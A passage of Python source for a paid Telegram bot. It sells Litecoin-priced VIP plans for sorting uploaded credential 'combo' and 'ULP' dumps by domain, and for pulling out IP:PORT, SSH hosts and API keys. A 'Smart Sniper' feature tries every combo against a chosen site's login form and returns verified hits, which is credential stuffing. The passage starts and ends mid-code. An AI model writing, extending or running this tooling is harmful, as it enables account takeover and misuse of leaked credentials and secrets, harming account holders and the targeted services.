                f"{e('mega')} Broadcasting… 📣", parse_mode=ParseMode.HTML)
            asyncio.create_task(_do_broadcast(ctx.bot, text, q.from_user.id))
            return

        if action == "bcast_no":
            ctx.user_data.pop("adm_broadcast", None)
            await _admin_show_dashboard(q, ctx)
            return

        if action == "locktoggle":
            locked, _ = is_locked()
            set_locked(not locked)
            await _admin_show_dashboard(q, ctx)
            await _safe_answer(q, "🔒 Bot locked." if not locked else "🔓 Bot unlocked.")
            return

        if action == "addresses":
            await _show_address_panel(q, ctx)
            return

        if action.startswith("addr_edit:"):
            coin = action[len("addr_edit:"):]
            ctx.user_data["adm_addr_coin"] = coin
            _set_state(ctx, S.ADM_ADDR)
            current = plans.get_address(coin)
            cur_txt = f"\n\nCurrent: <code>{esc(current)}</code>" if current else "\n\n<i>Not set</i>"
            await q.edit_message_text(
                f"💰 <b>Change {coin} Address</b>{cur_txt}\n\n"
                f"Send the new <b>{coin}</b> wallet address, or /cancel to abort.",
                parse_mode=ParseMode.HTML,
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("🔙 Back", callback_data="adm:addresses")
                ]])
            )
            return

        if action.startswith("addr_clear:"):
            coin = action[len("addr_clear:"):]
            plans.set_address(coin, "")
            await _safe_answer(q, f"{coin} address cleared.", show_alert=True)
            await _show_address_panel(q, ctx)
            return

        if action.startswith("giveplan:"):
            _, _, target_s, code = data.split(":", 3)
            try:
                target = int(target_s)
            except ValueError:
                await _safe_answer(q, "Bad target.", show_alert=True)
                return
            if code == "lifetime":
                grant_lifetime(target)
                desc = "lifetime 👑"
            else:
                pl = plans.plan(code)
                if not pl:
                    await _safe_answer(q, "Unknown plan.", show_alert=True)
                    return
                exp = grant_plan(target, code, pl["days"])
                desc = f"{pl['label']} (until {exp[:10]})"
            try:
                await send_html(ctx.bot, target,
                    f"{e('gift')} <b>🎁 An admin granted you {esc(desc)} access!</b> "
                    f"{e('crown')}\n{e('rocket')} Enjoy unlimited extractions!")
            except Exception:
                pass
            await _safe_answer(q, f"Granted {desc} to {target} ✅", show_alert=True)
            await _admin_show_dashboard(q, ctx)
            return

        if action.startswith("unbanid:"):
            target = action[len("unbanid:"):]
            try:
                unban_user(int(target))
            except ValueError:
                pass
            await _safe_answer(q, f"Unbanned {target} ✅", show_alert=True)
            await _admin_show_dashboard(q, ctx)
            return

        return

    # ── buy a plan: create a direct LTC order with QR ───────────────────────
    if data.startswith("buy:"):
        code = data[len("buy:"):]
        pl = plans.plan(code)
        if not pl:
            await _safe_answer(q, "Unknown plan.", show_alert=True)
            return
        buyer = q.from_user.id
        # Instant feedback FIRST so it never looks stuck while the price
        # quote + order are being created.
        try:
            await q.edit_message_text(
                f"{e('hourglass')} Generating your Litecoin invoice…",
                parse_mode=ParseMode.HTML)
        except Exception:
            pass
        try:
            o = await asyncio.wait_for(ltcpay.new_order(buyer, code), timeout=25)
        except Exception as exc:
            if isinstance(exc, asyncio.TimeoutError):
                exc = RuntimeError("price service timed out")
            try:
                await q.edit_message_text(
                    f"{e('no')} Couldn't create order: {esc(str(exc))}\n"
                    f"Please try again in a minute.",
                    parse_mode=ParseMode.HTML)
            except Exception:
                pass
            await _safe_answer(q, f"Couldn't create order: {exc}", show_alert=True)
            return
        amount = ltcpay.fmt_ltc(o["amount_sat"])
        addr   = o["address"]
        mins   = max(1, plans.INVOICE_TTL_SECONDS // 60)
        caption = (
            f"{e('cart')} <b>{esc(pl['label'])}</b> — <b>${pl['price']}</b> "
            f"(≈ {amount} LTC)\n\n"
            f"{e('money')} <b>Send EXACTLY this amount:</b>\n"
            f"<code>{amount}</code> LTC\n\n"
            f"{e('link')} <b>To this address:</b>\n<code>{esc(addr)}</code>\n\n"
            f"{e('spark')} The exact amount is <b>unique to your order</b> — "
            f"VIP unlocks <b>automatically</b> after "
            f"{plans.LTC_CONFIRMATIONS} confirmation(s), usually ~2–3 min.\n"
            f"{e('alarm')} Price locked for {mins} min. "
            f"Scan the QR or tap the button below 👇"
        )
        # NOTE: Telegram inline buttons only accept http/https/tg:// URLs, so the
        # litecoin: URI can't go in a url= button (it raises BadRequest). Use a
        # callback button that sends the URI as a tappable message instead.
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("💰 Open in wallet 📲",
                                  callback_data=f"payuri:{o['order_id']}")],
            [InlineKeyboardButton("✅ I've paid — check now 🔍",
                                  callback_data=f"check:{o['order_id']}")],
            [InlineKeyboardButton("🔄 Change plan 💎", callback_data="status")],
        ])
        qr = ltcpay.make_qr(addr, o["amount_sat"])
        try:
            try:
                await ctx.bot.send_photo(q.message.chat.id, photo=qr,
                                         caption=caption, parse_mode=ParseMode.HTML,
                                         reply_markup=kb)
            except BadRequest:
                qr.seek(0)
                await ctx.bot.send_photo(q.message.chat.id, photo=qr,
                                         caption=_TG_EMOJI.sub(r"\1", caption),
                                         parse_mode=ParseMode.HTML,
                                         reply_markup=kb)
        except Exception as exc:
            logger.exception("invoice send failed for order %s", o["order_id"])
            try:
                await q.edit_message_text(
                    f"Order <code>{esc(o['order_id'])}</code>\n"
                    f"Send EXACTLY <code>{amount}</code> LTC to:\n"
                    f"<code>{esc(addr)}</code>",
                    parse_mode=ParseMode.HTML, reply_markup=kb)
            except Exception:
                await _safe_answer(q, f"Couldn't show invoice: {exc}", show_alert=True)
            return
        try:
            await q.message.delete()
        except Exception:
            pass
        return

    # ── send litecoin: payment URI as a tappable message ────────────────────
    if data.startswith("payuri:"):
        order_id = data[len("payuri:"):]
        po = get_order(order_id)
        if not po:
            await _safe_answer(q, "Order not found or expired.", show_alert=True)
            return
        puri = ltcpay.payment_uri(po["address"], po["amount_sat"])
        await ctx.bot.send_message(
            q.message.chat.id,
            "💰 <b>Payment link</b> (tap to copy, paste in your wallet):\n"
            f"<code>{esc(puri)}</code>\n\n"
            f"Address: <code>{esc(po['address'])}</code>\n"
            f"Amount: <code>{ltcpay.fmt_ltc(po['amount_sat'])}</code> LTC",
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )
        await _safe_answer(q, "Payment link sent 👇")
        return

    # ── check a pending order now ───────────────────────────────────────────
    if data.startswith("check:"):
        order_id = data[len("check:"):]
        o = get_order(order_id)
        if not o:
            await _safe_answer(q, "Order not found.", show_alert=True)
            return
        if o["status"] == "paid":
            await _safe_answer(q, "Already activated ✅", show_alert=True)
            return
        await _safe_answer(q, "Checking the blockchain…")
        try:
            o = await ltcpay.check_one(
                order_id,
                on_detected=lambda od, t: _order_detected(ctx.bot, od, t),
                on_paid=lambda od, t: _activate_order(ctx.bot, od["order_id"]),
                on_late=lambda od, t: _order_late(ctx.bot, od, t),
            )
        except Exception as exc:
            await _safe_answer(q, f"Check failed: {exc}", show_alert=True)
            return
        st = o["status"] if o else "expired"
        if st == "paid":
            await _safe_answer(q, "Payment confirmed — you are VIP! 🎉", show_alert=True)
        elif st == "detected":
            await _safe_answer(q, "Payment seen! Waiting for confirmation…", show_alert=True)
        elif st == "expired":
            await _safe_answer(q, "This order expired. Tap a plan to make a new one.",
                           show_alert=True)
        else:
            await _safe_answer(q, "No payment yet. Send the exact amount, then tap again.",
                           show_alert=True)
        return

    # ── /login button ──────────────────────────────────────────────────────
    if data == "login_start":
        await _discard_pending(q.from_user.id)
        _login_pending[q.from_user.id] = {"step": "wait_phone"}
        try:
            await q.edit_message_text(
                _LOGIN_PHONE_PROMPT,
                parse_mode=ParseMode.HTML,
            )
        except Exception:
            pass
        return

    # ── /connect (session) button ──────────────────────────────────────────
    if data == "connect_start":
        uid_c = q.from_user.id
        _connect_pending.add(uid_c)
        try:
            await q.edit_message_text(
                _CONNECT_SESSION_PROMPT,
                parse_mode=ParseMode.HTML,
            )
        except Exception:
            pass
        return

    # ── Smart Sniper menu ──────────────────────────────────────────────────
    if data == "snipe:menu":
        lines = ctx.user_data.get("lines", [])
        if not lines:
            await q.edit_message_text("⚠️ File not loaded — send it again.")
            return
        s = await asyncio.to_thread(get_stats, lines)
        try:
            await q.edit_message_text(
                f"{e('snipe')} <b>Smart Sniper</b>\n"
                "Pick a domain — every combo is tried against that site's login "
                "form. Verified hits are saved and sent back as a .txt.",
                parse_mode=ParseMode.HTML,
                reply_markup=_kb_snipe(s["top_domains"]),
            )
        except Exception:
            pass
        return

    if data == "snipe:back":
        lines = ctx.user_data.get("lines", [])
        fname = ctx.user_data.get("file_name", "file.txt")
        if lines:
            await _show_domain_menu(q.message, ctx, lines, fname)
        return

    if data.startswith("snipe:dom:") or data == "snipe:all":
        domain = data[len("snipe:dom:"):] if data.startswith("snipe:dom:") else "*"
        fname  = ctx.user_data.get("file_name", "file.txt")
        task = asyncio.create_task(
            _run_sniper(q.message, ctx, q.from_user.id, domain, fname))
        ctx.user_data["_active_task"] = task
        try:
            await task
        except asyncio.CancelledError:
            pass
        finally:
            ctx.user_data.pop("_active_task", None)
        return

    # ── domain button clicked ──────────────────────────────────────────────
    if data.startswith("kw:"):
        domain  = data[3:]
        lines   = ctx.user_data.get("lines", [])
        fname   = ctx.user_data.get("file_name", "file.txt")
        full_ln = _mode(ctx) in ("full", "ulp", "all")
        if not lines:
            await ctx.bot.send_message(q.message.chat.id,
                                       "⚠️ File not loaded — send it again.")
            return
        await ctx.bot.send_chat_action(q.message.chat.id, ChatAction.TYPING)
        async with vip_gate(q.from_user.id if q.from_user else 0):
            results, label = await asyncio.to_thread(combo_extract, lines, domain, full_ln)
            results = _filter_mode_results(results, _mode(ctx))
        await _send_results(q.message, ctx, results, label, fname)

        # Re-show domain menu; preserve batch_info if batch is active
        batch_info = None
        queue = ctx.user_data.get("batch_queue")
        if queue is not None:   # batch_queue key exists → we're in a batch
            current = ctx.user_data.get("batch_current", 1)
            total   = ctx.user_data.get("batch_total", 1)
            batch_info = {"current": current, "total": total}

        await _show_domain_menu(q.message, ctx, lines, fname, batch_info=batch_info)
        return


# ── Processing ────────────────────────────────────────────────────────────────

async def _process_keywords(update: Update, ctx: ContextTypes.DEFAULT_TYPE, text: str):
    """Handle typed keyword(s) — extract combos then re-show domain menu."""
    keywords = parse_keywords(text)
    if not keywords:
        await reply_html(update.message,
            f"{e('warn')} <b>Type at least one keyword.</b>\n"
            f"{e('idea')} <i>Multiple keywords: comma-separated — e.g.</i> "
            f"<code>netflix, spotify, gmail.com</code>\n"
            f"{e('settings')} <i>Special:</i> <code>ip</code> · <code>ssh</code> · <code>api</code>")
        return

    msg     = update.effective_message
    full_ln = _mode(ctx) in ("full", "ulp", "all")

    # ── Batch URL mode: keyword entered before download starts ──────────────
    if ctx.user_data.get("batch_urls_pending"):
        batch_task = asyncio.create_task(_process_batch_urls_queue(msg, ctx, keywords))
        ctx.user_data["_active_task"] = batch_task
        try:
            await batch_task
        except asyncio.CancelledError:
            _reset(ctx)   # no extra message — cmd_cancel already said "🛑 Cancelling…"
        finally:
            ctx.user_data.pop("_active_task", None)
        return

    # ── /batchfiles mode: process queued Telegram files one by one ──────────
    if ctx.user_data.get("batchfiles_mode"):
        ctx.user_data.pop("batchfiles_mode", None)
        batch_task = asyncio.create_task(_process_batchfiles_queue(msg, ctx, keywords))
        ctx.user_data["_active_task"] = batch_task
        try:
            await batch_task
        except asyncio.CancelledError:
            try:
                await msg.reply_text("🛑 Batch cancelled.")
            except Exception:
                pass
            _reset(ctx)
        finally:
            ctx.user_data.pop("_active_task", None)
        return

    # ── Large Telegram file: download → stream extract (no RAM for full file) ─
    pending_tg = ctx.user_data.pop("pending_tg_id", None)
    if pending_tg:
        tg_name    = ctx.user_data.pop("pending_tg_name",    "file.txt")
        tg_size    = ctx.user_data.pop("pending_tg_size",    0)
        tg_chat_id     = ctx.user_data.pop("pending_tg_chat_id",     None)
        tg_msg_id      = ctx.user_data.pop("pending_tg_msg_id",      None)
        tg_fwd_chat_id = ctx.user_data.pop("pending_tg_fwd_chat_id", None)
        tg_fwd_msg_id  = ctx.user_data.pop("pending_tg_fwd_msg_id",  None)
        from tg_downloader import download_tg_file
        import time as _time

        tmp   = _make_tmp(ctx)
        fpath = os.path.join(tmp, tg_name)

        # ── Disk-space guard before heavy MTProto download ─────────────────
        if tg_size:
            space_err = _check_disk_space(tg_size)
            if space_err:
                await msg.reply_markdown(space_err)
                _reset(ctx)
                return

        # Show status immediately — no silent wait during MTProto handshake
        status_msg = await msg.reply_text(
            f"⏳ Connecting…  ·  {tg_name}  ({tg_size/1_048_576:.0f} MB)"
        )
        last_upd             = [0]
        _prev                = [0, _time.monotonic()]
        _start               = _time.monotonic()
        _tg_mode             = [None]
        # Per-chunk speed tracking — updated on every callback, not just on redraws.
        # _chunk_prev tracks [prev_done, prev_time] across all callbacks so the
        # inter-chunk rate reflects the true last-chunk throughput.
        _chunk_prev          = [0, _time.monotonic()]
        _latest_chunk_speed  = [None]   # cached; read on redraws

        async def _tg_mode_cb(label: str):
            _tg_mode[0] = label
            try:
                await status_msg.edit_text(
                    f"⚡ Downloading  ·  {tg_name}  ({tg_size/1_048_576:.0f} MB)\n"
                    f"{label}"
                )
            except Exception:
                pass

        async def _tg_prog(done, total):
            now = asyncio.get_running_loop().time()
            # ── Track per-chunk speed on every callback (before UI throttle) ──
            chunk_bytes = done - _chunk_prev[0]
            chunk_secs  = now  - _chunk_prev[1]
            if chunk_secs > 0.01 and chunk_bytes > 0:
                _latest_chunk_speed[0] = chunk_bytes / chunk_secs
            _chunk_prev[0] = done
            _chunk_prev[1] = now
            # ── UI throttle — edit the message at most every PROGRESS_UPDATE_INTERVAL ──
            if now - last_upd[0] < PROGRESS_UPDATE_INTERVAL:
                return
            last_upd[0] = now
            try:
                prog = _progress_text(done, total, _start, _prev,
                                      mode_label=_tg_mode[0] or "",
                                      chunk_speed=_latest_chunk_speed[0])
                head = (f"⚡ Downloading  ·  {tg_name}  ({tg_size/1_048_576:.0f} MB)"
                        if _tg_mode[0] else
                        f"⏳ Connecting…  ·  {tg_name}  ({tg_size/1_048_576:.0f} MB)")
                await status_msg.edit_text(head + "\n" + prog)
            except Exception:
                pass

        try:
            dl_task = asyncio.create_task(download_tg_file(
                pending_tg, fpath, _tg_prog,
                chat_id=tg_chat_id, message_id=tg_msg_id,
                fwd_chat_id=tg_fwd_chat_id, fwd_message_id=tg_fwd_msg_id,
                mode_cb=_tg_mode_cb,
                session_string=smartdb.get_session(msg.chat.id),
            ))
            ctx.user_data["_active_task"] = dl_task
            fpath = await dl_task
        except asyncio.CancelledError:
            try:
                await status_msg.edit_text("🛑 Download cancelled.")
            except Exception:
                pass
            _reset(ctx)
            return
        except Exception as exc:
            await status_msg.edit_text(f"❌ Download failed: {exc}")
            _reset(ctx)
            return
        finally:
            ctx.user_data.pop("_active_task", None)

        actual = os.path.getsize(fpath)
        await status_msg.edit_text(f"✅ Downloaded  ·  {tg_name}  ({actual/1_048_576:.1f} MB)")

        if is_archive(tg_name):
            ctx.user_data["file_name"]    = tg_name
            ctx.user_data["file_path"]    = fpath
            ctx.user_data["source"]       = "archive"
            ctx.user_data["archive_pass"] = None
            await _extract_archive_and_show_menu(msg, ctx)
            return

        # Stream-extract keyword by keyword — never load full file into RAM
        ctx.user_data["file_name"] = tg_name
        ctx.user_data["file_path"] = fpath
        ctx.user_data["large_file"] = True
        for kw in keywords:
            if not os.path.isfile(fpath):
                # A concurrent /cancel reset wiped tmp_dir mid-loop.
                await msg.reply_markdown(
                    f"⚠️ {tg_name} disappeared mid-extract.\n"
                    "Re-send the file and try again."
                )
                _reset(ctx)
                return
            await ctx.bot.send_chat_action(msg.chat.id, ChatAction.TYPING)
            if special_kind(kw):
                results, label = await asyncio.to_thread(extract_special_from_file, fpath, kw)
            else:
                results, label = await asyncio.to_thread(combo_extract_file, fpath, kw, full_ln)
            await _send_results(msg, ctx, results, label, tg_name)

        _set_state(ctx, S.WAIT_KEYWORD)
        await reply_html(msg,
            f"{e('ok')} <b>Done.</b>  Type more keywords any time — "
            f"comma-separated for several.\n"
            f"{e('idea')} <i>e.g.</i> <code>spotify, amazon, ip, api</code>\n"
            f"{e('info')} <i>/cancel to finish.</i>")
        return

    # ── Pre-download case: URL saved, not yet downloaded ───────────────────
    pending = ctx.user_data.pop("pending_url", None)
    if pending:
        fpath, fname, fsize = await _do_download(msg, ctx, pending)
        if not fpath:
            _reset(ctx)
            return
        ctx.user_data["file_name"] = fname
        ctx.user_data["file_path"] = fpath
        if is_archive(fname):
            # Turned out to be an archive — fall through to archive flow
            ctx.user_data["source"] = "archive"
            ctx.user_data["archive_pass"] = None
            await _extract_archive_and_show_menu(msg, ctx)
            return
        try:
            with open(fpath, "r", encoding="utf-8", errors="replace") as fh:
                lines = [ln.rstrip("\r\n") for ln in fh if ln.strip()]
        except Exception as exc:
            await msg.reply_text(f"❌ Could not read file: {exc}")
            _reset(ctx)
            return
        if not lines:
            await msg.reply_text("⚠️ File is empty.")
            _reset(ctx)
            return
        ctx.user_data["lines"] = lines
        ctx.user_data["source"] = "txt"
        for kw in keywords:
            await ctx.bot.send_chat_action(msg.chat.id, ChatAction.TYPING)
            await _extract_with_progress(msg, ctx, lines, kw, full_ln, fname)
        await _show_domain_menu(msg, ctx, lines, fname)
        return

    # ── Large file follow-up: stream from disk (no lines in RAM) ─────────
    if ctx.user_data.get("large_file") and ctx.user_data.get("file_path"):
        fpath = ctx.user_data["file_path"]
        fname = ctx.user_data.get("file_name") or os.path.basename(fpath)
        if not os.path.isfile(fpath):
            # Bot restarted — live /tmp state was wiped, but user_data
            # (PicklePersistence) survived, so this path is dangling.
            # Drop the stale refs and tell the user cleanly instead of
            # crashing with FileNotFoundError → <pre> traceback.
            ctx.user_data.pop("large_file", None)
            ctx.user_data.pop("file_path", None)
            try:
                shutil.rmtree(ctx.user_data.get("tmp_dir"), ignore_errors=True)
            except Exception:
                pass
            ctx.user_data.pop("tmp_dir", None)
            ctx.user_data.pop("file_name", None)
            _set_state(ctx, S.IDLE)
            await msg.reply_text(
                f"⚠️ {fname} is no longer on disk (bot restarted).\n"
                "Send the file (or its link) again, then type your keyword."
            )
            return
        for kw in keywords:
            if not os.path.isfile(fpath):
                await msg.reply_markdown(
                    f"⚠️ {fname} disappeared mid-extract (bot restarted).\n"
                    "Re-send the file and try again."
                )
                _reset(ctx)
                return
            await ctx.bot.send_chat_action(msg.chat.id, ChatAction.TYPING)
            if special_kind(kw):
                results, label = await asyncio.to_thread(extract_special_from_file, fpath, kw)
            else:
                results, label = await asyncio.to_thread(combo_extract_file, fpath, kw, full_ln)
            await _send_results(msg, ctx, results, label, fname)
        _set_state(ctx, S.WAIT_KEYWORD)
        await msg.reply_markdown(
            "✅ Done! Type another keyword (or several, comma-separated), or /cancel to finish."
        )
        return

    # ── Normal case: lines already in memory ──────────────────────────────
    lines   = ctx.user_data.get("lines", [])
    fname   = ctx.user_data.get("file_name", "file.txt")

    if not lines:
        await msg.reply_text("⚠️ No file loaded — send a file or link first.")
        _reset(ctx)
        return

    proc_msg = await msg.reply_text(
        f"⚙️ Processing for: `{', '.join(keywords)}`…",
        parse_mode=ParseMode.MARKDOWN,
    )

    try:
        for kw in keywords:
            await ctx.bot.send_chat_action(msg.chat.id, ChatAction.TYPING)
            await _extract_with_progress(msg, ctx, lines, kw, full_ln, fname)
    except Exception as exc:
        logger.exception("Processing error")
        await msg.reply_text(f"❌ Error during processing: {exc}")
    finally:
        try:
            await proc_msg.delete()
        except Exception:
            pass

    # Re-show domain menu; preserve batch_info if batch is active
    batch_info = None
    queue = ctx.user_data.get("batch_queue")
    if queue is not None:
        current = ctx.user_data.get("batch_current", 1)
        total   = ctx.user_data.get("batch_total", 1)
        batch_info = {"current": current, "total": total}

    await _show_domain_menu(msg, ctx, lines, fname, batch_info=batch_info)


async def _process_batchfiles_queue(msg, ctx: ContextTypes.DEFAULT_TYPE, keywords: list):
    """
    Download and stream-extract each file in batchfiles_queue.
    Results are MERGED per keyword across ALL files → one output file per keyword.
    """
    from tg_downloader import download_tg_file
    import time as _time

    queue   = ctx.user_data.get("batchfiles_queue", [])
    total   = len(queue)
    full_ln = _mode(ctx) in ("full", "ulp", "all")
    tmp     = _make_tmp(ctx)

    await reply_html(
        msg,
        card("settings", "BATCH FILES", (
            f"{e('box')} <b>{total} file(s)</b>  ·  key <code>{esc(', '.join(keywords))}</code>\n"
            f"{e('hourglass')} <i>Downloading &amp; extracting — combined results sent at the end…</i>"))
    )

    # keyword → {seen set for dedup, results list}
    merged: dict[str, dict] = {kw: {"seen": set(), "results": [], "label": kw} for kw in keywords}

    for idx, file_info in enumerate(queue, 1):
        fid   = file_info["file_id"]
        fname = file_info["name"]
        fsize = file_info["size"]
        fpath = os.path.join(tmp, f"{idx}_{fname}")

        status_msg = await msg.reply_text(
            f"⏳ Connecting…  ·  [{idx}/{total}] {fname}  ({fsize/1_048_576:.0f} MB)"
        )
        last_upd = [0]
        _prev    = [0, _time.monotonic()]
        _start   = _time.monotonic()

        _ml = [None]  # shared mutable mode label for this file

        async def _mode_cb(label: str, _sm=status_msg, _fn=fname, _fs=fsize, _i=idx, _t=total, _ml=_ml):
            _ml[0] = label
            try:
                await _sm.edit_text(
                    f"⚡ Downloading  ·  [{_i}/{_t}] {_fn}  ({_fs/1_048_576:.0f} MB)\n"
                    f"{label}"
                )
            except Exception:
                pass

        async def _prog(done, total_b, _sm=status_msg, _fn=fname, _i=idx, _t=total, _ml=_ml):
            now = asyncio.get_running_loop().time()
            if now - last_upd[0] < PROGRESS_UPDATE_INTERVAL:
                return
            last_upd[0] = now
            head = f"⚡ Downloading  ·  [{_i}/{_t}] {_fn}"
            txt = head + "\n" + _progress_text(done, total_b, _start, _prev,
                                                mode_label=_ml[0] or "")
            try:
                await _sm.edit_text(txt)
            except Exception:
                pass

        # ── Disk-space guard ──────────────────────────────────────────────
        if fsize:
            space_err = _check_disk_space(fsize)
            if space_err:
                try:
                    await status_msg.edit_text(
                        f"⛔ [{idx}/{total}] {fname} — skipped\n{space_err}"
                    )
                except Exception:
                    pass
                continue

        # ── Download ──────────────────────────────────────────────────────
        try:
            if fsize > MAX_TG_FILE:
                dl_task = asyncio.create_task(download_tg_file(
                    fid, fpath, _prog,
                    chat_id=file_info.get("chat_id"),
                    message_id=file_info.get("msg_id"),
                    mode_cb=_mode_cb,
                    session_string=smartdb.get_session(msg.chat.id),
                ))
                ctx.user_data["_active_task"] = dl_task
                try:
                    fpath = await dl_task
                finally:
                    ctx.user_data.pop("_active_task", None)
            else:
                await status_msg.edit_text(f"[{idx}/{total}] {fname}\n⏳ Downloading…")
                tg = await ctx.bot.get_file(fid)
                await tg.download_to_drive(fpath)
        except asyncio.CancelledError:
            try:
                await status_msg.edit_text(f"🛑 [{idx}/{total}] {fname} — cancelled.")
            except Exception:
                pass
            raise   # propagate up to the batch task wrapper
        except Exception as exc:
            await status_msg.edit_text(f"❌ [{idx}/{total}] {fname} — download failed: {exc}")
            continue

        # Let the user know extraction is starting
        try:
            await status_msg.edit_text(
                f"⏳ [{idx}/{total}] Extracting {fname}  ({fsize/1_048_576:.1f} MB)…"
            )
        except Exception:
            pass

        # ── Extract & accumulate into merged dict ─────────────────────────
        kw_counts = []
        for kw in keywords:
            try:
                if special_kind(kw):
                    results, label = await asyncio.to_thread(extract_special_from_file, fpath, kw)
                else:
                    results, label = await asyncio.to_thread(combo_extract_file, fpath, kw, full_ln)
                bucket = merged[kw]
                bucket["label"] = label   # keep the formatted label (e.g. "@netflix.com")
                added = 0
                for r in results:
                    key = r.lower()
                    if key not in bucket["seen"]:
                        bucket["seen"].add(key)
                        bucket["results"].append(r)
                        added += 1
                kw_counts.append(f"`{label}` +{added:,}")
            except Exception as exc:
                kw_counts.append(f"`{kw}` ❌ {exc}")

        summary = " │ ".join(kw_counts) if kw_counts else "—"
        try:
            await status_msg.edit_text(
                f"✅ [{idx}/{total}] {fname}  ({fsize/1_048_576:.1f} MB)\n{summary}"
            )
        except Exception:
            pass

        # Free disk immediately after processing this file
        try:
            os.remove(fpath)
        except Exception:
            pass

    # ── Send one combined file per keyword ────────────────────────────────
    await msg.reply_markdown(f"📦 *Sending combined results for {total} file(s)…*")

    any_sent = False
    for kw in keywords:
        bucket  = merged[kw]
        results = bucket["results"]
        label   = bucket["label"]
        count   = len(results)

        if not results:
            await msg.reply_text(f"❌ No results found for {label} across all files.")
            continue

        unit    = "results" if label in ("IP:PORT", "IP:22", "API Keys") else "combos"
        safe    = _safe_label_name(label)
        outname = f"{safe}_combined.txt"
        await ctx.bot.send_document(
            chat_id  = msg.chat.id,
            document = io.BytesIO("\n".join(results).encode()),
            filename = outname,
            caption  = f"🗂 {label} • {count:,} {unit} (merged {total} files)",
        )
        any_sent = True

    uid = msg.from_user.id if msg.from_user else msg.chat.id
    n = await _persist_session_ulps(ctx, uid)
    done_note = "Send new files or use /batchfiles again."
    if n:
        done_note += f"\n📦 {n} ULP file(s) kept in storage."
    await msg.reply_markdown(
        f"✅ *Done — {total} file(s) merged.*\n"
        f"{done_note}"
    )
    _reset(ctx)


async def _process_batch_urls_queue(msg, ctx: ContextTypes.DEFAULT_TYPE, keywords: list):
    """
    Download each URL in batch_urls_pending, stream-extract with pre-set keywords,
    send one combined result file per keyword at the end.
    Uses a SINGLE status message that is edited throughout — no new messages mid-batch.
    """
    from downloader import download as dl_download
    import time as _time

    urls    = ctx.user_data.pop("batch_urls_pending", [])
    total   = len(urls)
    full_ln = _mode(ctx) in ("full", "ulp", "all")
    tmp     = _make_tmp(ctx)

    merged: dict[str, dict] = {kw: {"seen": set(), "results": [], "label": kw} for kw in keywords}

    # ONE message created here — everything below only edits it
    status_msg = await reply_html(
        msg,
        card("settings", "BATCH DOWNLOAD", (
            f"🔗 <b>{total} link(s)</b>  ·  key <code>{esc(', '.join(keywords))}</code>\n"
            f"{e('hourglass')} <i>Downloading &amp; extracting — combined results sent at the end…</i>"))
    )

    for idx, url in enumerate(urls, 1):
        ctx.user_data["batch_current"] = idx
        ctx.user_data["batch_total"]   = total

        try:
            await status_msg.edit_text(f"⏳ Downloading…  ·  [{idx}/{total}]")
        except Exception:
            pass

        # ── Progress callback ───────────────────────────────────────────────
        last_upd = [0.0]
        _prev    = [0, _time.monotonic()]
        _start   = _time.monotonic()
        _cur_mode = [""]

        async def _on_mode(label: str, _idx=idx):
            _cur_mode[0] = label
            try:
                await status_msg.edit_text(
                    f"⚡ Downloading  ·  [{_idx}/{total}]\n{label}")
            except Exception:
                pass

        async def _prog(done, tot, worker_speeds=None, worker_statuses=None, _idx=idx):
            now = asyncio.get_running_loop().time()
            if now - last_upd[0] < PROGRESS_UPDATE_INTERVAL:
                return
            last_upd[0] = now
            bar = _progress_text(done, tot, _start, _prev, worker_speeds, worker_statuses,
                                 mode_label=_cur_mode[0])
            try:
                await status_msg.edit_text(
                    f"⚡ Downloading  ·  [{_idx}/{total}]\n{bar}")
            except Exception:
                pass

        # ── Download ────────────────────────────────────────────────────────
        _chat_id2 = msg.chat.id
        _user_id2 = msg.from_user.id if msg.from_user else _chat_id2
        try:
            fpath = await dl_download(url, tmp, _prog, mode_cb=_on_mode,
                                      user_id=_user_id2, chat_id=_chat_id2)
        except asyncio.CancelledError:
            try:
                await status_msg.edit_text(f"🛑 [{idx}/{total}] Download cancelled.")
            except Exception:
                pass
            raise
        except Exception as exc:
            try:
                await status_msg.edit_text(f"❌ [{idx}/{total}] Download failed: {exc}")
            except Exception:
                pass
            continue

        fname = os.path.basename(fpath)
        fsize = os.path.getsize(fpath)

        # URL flow os.remove()s the source after extraction — archive it now.
        try:
            await _persist_one_file(ctx, _user_id2, fpath, fname)
        except Exception as exc:
            logger.warning("ULP store failed (%s): %s", fname, exc)

        try:
            await status_msg.edit_text(
                f"⏳ [{idx}/{total}] Extracting {fname}  ({fsize/1_048_576:.1f} MB)…"
            )
        except Exception:
            pass

        # ── Extract & accumulate ────────────────────────────────────────────
        kw_counts = []
        cancelled_during_extract = False
        for kw in keywords:
            try:
                if special_kind(kw):
                    results, label = await asyncio.to_thread(extract_special_from_file, fpath, kw)
                else:
                    results, label = await asyncio.to_thread(combo_extract_file, fpath, kw, full_ln)
                merged[kw]["label"] = label
                added = 0
                for r in results:
                    key = r.lower()
                    if key not in merged[kw]["seen"]:
                        merged[kw]["seen"].add(key)
                        merged[kw]["results"].append(r)
                        added += 1
                kw_counts.append(f"`{label}` +{added:,}")
            except asyncio.CancelledError:
                cancelled_during_extract = True
                break
            except Exception as exc:
                kw_counts.append(f"`{kw}` ❌ {exc}")

        try:
            os.remove(fpath)
        except Exception:
            pass

        if cancelled_during_extract:
            try:
                await status_msg.edit_text(f"🛑 [{idx}/{total}] Cancelled.")
            except Exception:
                pass
            raise asyncio.CancelledError()

        summary = " │ ".join(kw_counts) if kw_counts else "—"
        try:
            await status_msg.edit_text(
                f"✅ [{idx}/{total}] {fname}  ({fsize/1_048_576:.1f} MB)\n{summary}"
            )
        except Exception:
            pass

    # ── Send combined results ───────────────────────────────────────────────
    try:
        await status_msg.edit_text(f"📦 Sending combined results for {total} file(s)…")
    except Exception:
        pass

    for kw in keywords:
        bucket  = merged[kw]
        results = bucket["results"]
        label   = bucket["label"]
        count   = len(results)

        if not results:
            await msg.reply_text(f"❌ No results found for {label} across all {total} file(s).")
            continue

        unit    = "results" if label in ("IP:PORT", "IP:22", "API Keys") else "combos"
        safe    = _safe_label_name(label)
        outname = f"{safe}_combined.txt"
        await ctx.bot.send_document(
            chat_id  = msg.chat.id,
            document = io.BytesIO("\n".join(results).encode()),
            filename = outname,
            caption  = f"🗂 {label} • {count:,} {unit} (merged {total} files)",
        )

    try:
        await status_msg.edit_text(
            f"✅ Done — {total} link(s) processed.\n"
            "Send new links or files anytime."
        )
    except Exception:
        pass
    _reset(ctx)


async def _batch_advance(msg, ctx: ContextTypes.DEFAULT_TYPE):
